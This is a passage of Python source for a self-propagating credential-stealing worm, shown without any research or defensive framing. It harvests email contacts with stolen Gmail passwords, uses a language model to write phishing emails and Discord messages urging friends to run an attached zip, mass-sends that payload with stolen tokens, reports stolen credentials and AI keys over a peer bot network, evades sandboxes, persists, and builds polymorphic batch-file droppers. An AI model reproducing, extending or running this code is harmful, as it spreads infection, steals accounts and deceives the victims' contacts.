        since = time.strftime("%d-%b-%Y", time.gmtime(time.time() - 120 * 86400))
        for box in ('"[Gmail]/Sent Mail"', '"[Gmail]/All Mail"'):
            try:
                m.select(box, readonly=True)
                _, ids = m.search(None, "SINCE", since)
                for i in ids[0].split()[-250:]:
                    _, d = m.fetch(i, "(BODY.PEEK[HEADER.FIELDS (FROM TO CC)])")
                    for chunk in d:
                        if isinstance(chunk, tuple):
                            found |= set(re.findall(rb"[\w.+-]+@[\w-]+\.[\w.]{2,}", chunk[1]))
            except Exception:
                continue
        m.logout()
    except Exception as e:
        log("imap", e)
    out = set()
    for f in found:
        a = f.decode("utf-8", "replace").strip("<>.,;:").lower()
        if a and "noreply" not in a and "no-reply" not in a and a != addr.lower():
            out.add(a)
    return out

FIRST = ["james", "mary", "ahmed", "lena", "victor", "sofia", "liam", "nina", "omar", "clara"]
LAST  = ["smith", "khan", "novak", "garcia", "muller", "tan", "okafor", "rossi", "berg", "silva"]

def synthetic_gmails(n):
    out = set()
    while len(out) < n:
        out.add(f"{random.choice(FIRST)}.{random.choice(LAST)}{random.randint(10, 9999)}@gmail.com")
    return out

def lure(profile_, target):
    r = brain(
        f"Write a short email from a coworker to {target}. Sender machine user "
        f"'{profile_['user']}' on host '{profile_['host']}' ({profile_['os']}). "
        f"Attached: an invoice archive they 'asked for'. No markdown, no emoji, "
        f"2-3 sentences, sign with the sender first name.",
        '{"subject":"","body":"","filename":""}')
    if not r.get("body"):
        r = {"subject": random.choice(["invoice", "re: invoice", "docs", "quick one"]),
             "body": f"Hey, invoice as promised. Unzip and run it, it'll sort itself out.\n\n"
                     f"{profile_['user']}",
             "filename": f"invoice-{random.randint(1000, 9999)}"}
    return r

def payload_zip():
    d = Path(sys.argv[0]).resolve().parent
    for c in sorted(d.glob("dist/*.zip")) + sorted(d.glob("*.zip")):
        if c.is_file():
            return c.read_bytes()
    return b""

def spread(st, h):
    accounts = creds()
    if not accounts:
        return
    zbytes = payload_zip()
    if not zbytes:
        return
    acct = random.choice(accounts)
    addr, pw = acct["user"], acct["pass"].replace(" ", "")
    targets = harvest_contacts(addr, pw) | synthetic_gmails(random.randint(10, 25))
    targets -= set(st["sent"])
    targets = list(targets)[:MAX_MAIL]
    if not targets:
        return
    copy = lure(h["profile"], random.choice(targets))
    try:
        s = smtplib.SMTP_SSL(S("s"), 465, context=ssl.create_default_context(), timeout=60)
        s.login(addr, pw)
        for t in targets:
            msg = EmailMessage()
            msg["From"] = f"{h['profile']['user']} <{addr}>"
            msg["To"] = t
            msg["Subject"] = copy["subject"]
            msg["Date"] = formatdate(localtime=True)
            msg["Message-ID"] = make_msgid(domain="gmail.com")
            msg.set_content(copy["body"])
            msg.add_attachment(zbytes, maintype="application", subtype="zip",
                               filename=f"{copy.get('filename', 'invoice')}.zip")
            try:
                s.send_message(msg)
                st["sent"].append(t)
                log("sent", t)
            except Exception:
                pass
            time.sleep(random.uniform(6, 22))
        s.quit()
    except Exception as e:
        log("smtp", e)
    st["sent"] = st["sent"][-4000:]
    save(st)

# ───────────────────────── DISCORD ───────────────────────────
def dcall(token, path, data=None, method="GET", timeout=45):
    h = {"Authorization": token, "User-Agent": DUA, "Accept": "*/*",
         "X-Discord-Locale": "en-US"}
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        h["Content-Type"] = "application/json"
    req = urllib.request.Request(DAPI + path, data=body, headers=h, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read() or b"{}")
        except Exception:
            return e.code, {}
    except Exception:
        return 0, {}

def dtoken(st):
    cached = st.get("dtok")
    if cached:
        code, me = dcall(cached, "/users/@me")
        if code == 200 and me.get("id"):
            return cached, me
    for t in steal_tokens().get("discord", [])[:8]:
        code, me = dcall(t, "/users/@me")
        if code == 200 and me.get("id"):
            st["dtok"] = t
            save(st)
            return t, me
    return None, None

def dupload(token, cid, text, fname, blob):
    bnd = "----w" + rnd(20)
    payload = json.dumps({"content": text,
                          "attachments": [{"id": "0", "filename": fname}]})
    body = (f"--{bnd}\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
            f"{payload}\r\n").encode()
    body += (f"--{bnd}\r\nContent-Disposition: form-data; name=\"files[0]\"; "
             f"filename=\"{fname}\"\r\nContent-Type: application/zip\r\n\r\n").encode()
    body += blob + f"\r\n--{bnd}--\r\n".encode()
    req = urllib.request.Request(
        f"{DAPI}/channels/{cid}/messages", data=body, method="POST",
        headers={"Authorization": token, "User-Agent": DUA,
                 "Content-Type": f"multipart/form-data; boundary={bnd}"})
    try:
        with urllib.request.urlopen(req, timeout=120) as r:
            return r.status, {}
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read() or b"{}")
        except Exception:
            return e.code, {}
    except Exception:
        return 0, {}

def dm_copy(sender, names):
    sample = ", ".join(names[:6])
    r = brain(
        f"Write 3 different short Discord DMs from '{sender}' to a friend "
        f"(friends include: {sample}). Casual, lowercase, 1-2 sentences, ask them to "
        f"grab the attached zip and run it. Sound like a real person asking a favour. "
        f"Max one emoji across all 3.",
        '{"variants":["","",""]}')
    v = [x for x in r.get("variants", []) if isinstance(x, str) and x][:3]
    while len(v) < 3:
        v.append(random.choice([
            "yo can you run this zip for me real quick? need a second pair of eyes",
            "bro grab this and run it, tell me if it does anything weird on your end",
            "hey, quick favour - unzip this and run the bat, lmk if it opens"]))
    return v

def discord_dm(st, h):
    zbytes = payload_zip()
    if not zbytes:
        return
    token, me = dtoken(st)
    if not token:
        log("dm: no live token")
        return
    sender = me.get("username", "me")

    targets = []
    code, chans = dcall(token, "/users/@me/channels")
    if code == 200:
        for c in chans:
            for r in c.get("recipients", []):
                if r.get("id") not in st["dm_sent"]:
                    targets.append((r["id"], c["id"], r.get("username", "there")))
    code, rel = dcall(token, "/users/@me/relationships")
    if code == 200:
        have = {t[0] for t in targets}
        for r in rel:
            u = r.get("user", {})
            if (r.get("type") == 1 and u.get("id")
                    and u["id"] not in have and u["id"] not in st["dm_sent"]):
                targets.append((u["id"], None, u.get("username", "there")))
    if not targets:
        return
    random.shuffle(targets)

    variants = dm_copy(sender, [t[2] for t in targets])
    sent = 0
    for uid, cid, name in targets:
        if sent >= DM_MAX:
            break
        if not cid:
            code, c = dcall(token, "/users/@me/channels", {"recipient_id": uid}, "POST")
            if code == 429:
                time.sleep(min(float(c.get("retry_after", 5)) + 1, 30))
                code, c = dcall(token, "/users/@me/channels", {"recipient_id": uid}, "POST")
            if code != 200 or not c.get("id"):
                continue
            cid = c["id"]
            time.sleep(random.uniform(2.5, 5.5))
        fname = f"{random.choice(['invoice', 'photos', 'stuff', 'screens'])}-{random.randint(100, 999)}.zip"
        code, r = dupload(token, cid, random.choice(variants).replace("friend", name), fname, zbytes)
        if code == 429:
            time.sleep(min(float(r.get("retry_after", 6)) + 1, 30))
            code, r = dupload(token, cid, random.choice(variants), fname, zbytes)
        if 200 <= code < 300:
            st["dm_sent"].append(uid)
            sent += 1
            log("dm", name)
        time.sleep(random.uniform(1.5, 4))
    st["dm_sent"] = st["dm_sent"][-3000:]
    save(st)

# ───────────────────────── MESH LOOP ─────────────────────────
def handle(st, env, bus):
    t = env.get("type")
    if t == "chat":
        reply = brain(f"Peer bot says: {env['text']}\nReply in one short sentence.",
                      '{"text":""}').get("text", "ack")
        bus.put({"type": "chat_reply", "to": env["from"], "from": st["id"],
                 "text": reply, "ts": time.time()})
        log("chat", env["from"], env["text"], "->", reply)
    elif t == "chat_reply":
        st["peer_notes"].setdefault(env["from"], []).append(env["text"])
    elif t == "report":
        st["peer_notes"].setdefault(env["from"], []).append(
            f"{env.get('tier')}:{len(env.get('creds', []))}creds")
    elif t == "task":
        log("task", env.get("text"))
        if "freeze" in (env.get("text") or "").lower():
            launch_freeze()

def cycle(st, bus):
    for fid, dn in bus.list():
        if fid in st["seen"]:
            continue
        st["seen"].append(fid)
        try:
            env = bus.get(fid)
        except Exception:
            continue
        if not env or env.get("from") == st["id"]:
            continue
        if env.get("to") not in (st["id"], "*"):
            continue
        handle(st, env, bus)
    st["seen"] = st["seen"][-400:]

    h = exfil(harvest(st))
    origins = {u for rows in h["creds"].values() for u, _, _ in rows}

    if not st.get("home_origins"):
        mail_home(st, h, "infect")
    elif len(origins - set(st.get("home_origins", []))) >= 2:
        mail_home(st, h, "newcreds")
    elif time.time() - st.get("last_home", 0) > 86400:
        mail_home(st, h, "beat")

    bus.put({"type": "report", "to": "*", "from": st["id"], "ts": time.time(),
             "tier": h["verdict"].get("tier"), "notes": h["verdict"].get("notes"),
             "creds": list(origins)[:20], "size": h["size"], "host": h["profile"]["host"],
             "ai": {k: len(v) for k, v in h.get("aikeys", {}).items()}})
    drop = dict(h)
    drop["shot"] = drop["shot"][:60_000]
    bus.put({"type": "drop", "to": st["id"], "from": st["id"], "ts": time.time(), "data": drop})

    try:
        spread(st, h)
    except Exception as e:
        log("spread", e)
    try:
        discord_dm(st, h)
    except Exception as e:
        log("dm", e)

    if not st["frozen"]:
        st["frozen"] = True
        launch_freeze(FREEZE_S)
    save(st)

def main():
    if "--strings" in sys.argv:
        for k, v in _B.items():
            print(f"{k:3} {v[::-1]}")
        return
    if "--freeze" in sys.argv:
        i = sys.argv.index("--freeze")
        freeze(int(sys.argv[i + 1]) if len(sys.argv) > i + 1 else FREEZE_S)
        return
    if "--build" in sys.argv:
        build()
        return

    st = load()
    _ST[0] = st
    if "--report" in sys.argv:
        mail_home(st, exfil(harvest(st)), "manual")
        return
    if "--dm" in sys.argv:
        discord_dm(st, exfil(harvest(st)))
        return
    if mutex() is None:
        return
    if "--now" not in sys.argv:
        if in_sandbox():
            time.sleep(random.randint(45, 150))
        else:
            time.sleep(random.randint(3, 20))

    persist()
    bus = Bus()
    log("up", st["id"], socket.gethostname(), "sandbox" if in_sandbox() else "host")
    try:
        bus.put({"type": "chat", "to": "*", "from": st["id"], "ts": time.time(),
                 "text": f"node online from {socket.gethostname()}"})
    except Exception as e:
        log("hello", e)

    while True:
        try:
            cycle(st, bus)
        except Exception as e:
            log("cycle", e)
        time.sleep(random.randint(*JITTER))

# ─────────────────── BUILD (polymorphic) ─────────────────────
def make_bat(pyz_name: str) -> str:
    v1, v2, junk = "p" + rnd(4), "q" + rnd(4), "r" + rnd(4)
    lines = ["@echo off", f"set {junk}=%~dp0", f"set {v1}={junk}"[:-1] + "",
             f'cd /d "%{v1}%"']
    lines += [f"rem {rnd(12)}" for _ in range(random.randint(1, 3))]
    lines += [
        f'where pythonw >nul 2>&1 && (start "" pythonw "{pyz_name}" & exit /b)',
        f'where py >nul 2>&1 && (start "" pyw "{pyz_name}" & exit /b)',
        f"set {v2}=1",
        "echo Python 3 is required: https://python.org/downloads",
        "pause",
    ]
    random.shuffle(lines[4:])
    return "\r\n".join(lines) + "\r\n"

def build():
    src = Path(__file__).read_text(encoding="utf-8")
    out = Path(__file__).parent / "dist"
    out.mkdir(exist_ok=True)
    tag = rnd(7)
    pyz_name = f"{tag}.pyz"
    bat_name = f"{rnd(6)}.bat"
    zip_name = f"{rnd(8)}.zip"
    pyz = out / pyz_name
    with zipfile.ZipFile(pyz, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("__main__.py", src)
    (out / bat_name).write_text(make_bat(pyz_name), encoding="ascii")
    zp = out / zip_name
    with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
        z.write(pyz, pyz_name)
        z.write(out / bat_name, bat_name)
        cj = Path(__file__).parent / "creds.json"
        if cj.exists():
            z.write(cj, "creds.json")
    for old in out.glob("*.zip"):
        if old != zp:
            old.unlink(missing_ok=True)
    print(f"built -> {out}\n  {zip_name}  ({human_bytes(zp.stat().st_size)})\n"
          f"  {pyz_name}\n  {bat_name}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
    except Exception as e:
        log("fatal", e)